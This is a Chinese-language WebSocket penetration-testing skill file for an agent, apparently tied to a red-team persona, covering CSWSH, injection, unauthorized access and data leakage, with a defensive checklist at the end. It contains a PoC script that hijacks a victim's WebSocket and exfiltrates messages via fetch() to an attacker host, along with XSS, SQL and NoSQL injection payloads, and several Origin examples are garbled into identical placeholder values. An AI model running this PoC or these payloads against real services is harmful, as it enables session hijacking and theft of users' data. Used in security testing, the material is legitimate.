---
skill: websocket-security
name: websocket-attack-skill
description: WebSocket安全测试专项 v1.0 — CSWSH劫持(Origin欺骗+PoC生成)+消息注入+未授权连接+会话劫持+信息泄露。RFC 6455 §10.2 SOP不适用WebSocket是根因
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# websocket-attack v1.0 — WebSocket全攻击面（CSWSH+注入+劫持）

## 核心认知

**WebSocket不受浏览器SOP限制。RFC 6455 §10.2明确：安全完全依赖服务端Origin头校验。开发者的"SHOULD"被读成"可以不做"→这是CSWSH大面积存在的根本原因。Black Hills InfoSec报告：每个有WebSocket的渗透都发现了CSWSH。**

## 触发条件（任一满足）
- JS源码含 `new WebSocket(` `ws://` `wss://`
- Chrome Network面板看到 `101 Switching Protocols`
- Burp WebSockets History非空

## 攻击矩阵

### [1] WebSocket发现（30秒）

```
Chrome list_network_requests → filter WS
Chrome evaluate_script → 搜索JS源码:
  /new WebSocket\(["'][w]s[s]?:\/\/[^"']+/g
  /socket\.io/  /stomp/  /signalr/  /sockjs/
Burp → Proxy → WebSockets History tab → 列出所有ws连接
```

### [2] CSWSH检测 — Origin头欺骗（核心）

```
Burp Repeater → WebSocket → Clone连接 →
改 Origin: https://example.com →
点Connect →

返回101 Switching Protocols → ✅ 漏洞确认（CSWSH）
返回403/400 → 服务端做了Origin校验

同时测试:
  Origin: null (iframe sandbox场景)
  Origin: https://example.com (子域名混淆)
  Origin: https://example.com (改为同源, 测试是否只检查同源)
  删除Origin头 → 是否默认接受?
```

### [3] 认证方式审计

```
检查WebSocket握手请求中:
  Cookie: session=xxx  → Cookie认证 → CSWSH高危
  Authorization: Bearer xxx → Token认证 → CSWSH低风险
  无任何认证 → 未授权WebSocket → 直接利用

检查Cookie SameSite:
  SameSite=None → 直接CSWSH
  SameSite=Lax → 需要同站上下文（子域名XSS可触发）
  SameSite=Strict → 最安全，但仍需验证Origin
```

### [4] CSWSH PoC生成

```html
<!-- 通用PoC模板 -->
<script>
var ws = new WebSocket('wss://example.com/ws-endpoint');
ws.onopen = function() {
    ws.send('{"action":"subscribe","channel":"admin"}'); // 尝试特权操作
};
ws.onmessage = function(event) {
    // 外带数据到攻击者服务器
    fetch('https://example.com/?data=' + btoa(event.data), {mode: 'no-cors'});
};
</script>
```

### [5] WebSocket消息注入

```
Burp Repeater → WebSocket → 发送畸形消息:
  空消息 / 超长消息(100KB) / 特殊字符(\x00 \r\n) / 
  XSS payload: <img src=x onerror=alert(1)>
  SQLi: {"filter":"1' OR '1'='1"}
  NoSQLi: {"$gt":""}
  XXE/DTD (如果是XML格式)
  遍历action: {"action":"read"} / "delete" / "admin" / "export"
```

### [6] 未授权访问测试

```
去Cookie去Auth头 → 连接WebSocket → 能否收到推送?
发送"SUBSCRIBE admin" → 能否订阅管理员频道?
发送"READ user/1" → 能否跨用户读取?
```

### [7] 信息泄露

```
监听所有ws.onmessage推送 → 是否含:
  JWT token / session ID / 用户手机号/邮箱 / 内网IP
  调试信息 / 堆栈跟踪 / SQL错误
```

## 验收标准

| 信号 | 判定 |
|------|------|
| 改Origin为evil.com → 101 | ✅ CSWSH确认 |
| 无Cookie连接成功 | ✅ 未授权WebSocket |
| 消息注入后服务端报错 | ✅ 注入点确认 |
| 订阅admin频道成功 | ✅ 越权确认 |
| 推送消息含敏感数据 | ✅ 信息泄露确认 |

## 防御检测清单（测试时对照检查）

- [ ] Origin头严格白名单（非通配符）
- [ ] 握手阶段验证Session/Token
- [ ] SameSite=Strict on Cookie
- [ ] 首条消息含CSRF Token
- [ ] 消息大小限制
- [ ] 输入过滤（JSON/XML/二进制）

Related: [[red-team-persona]]
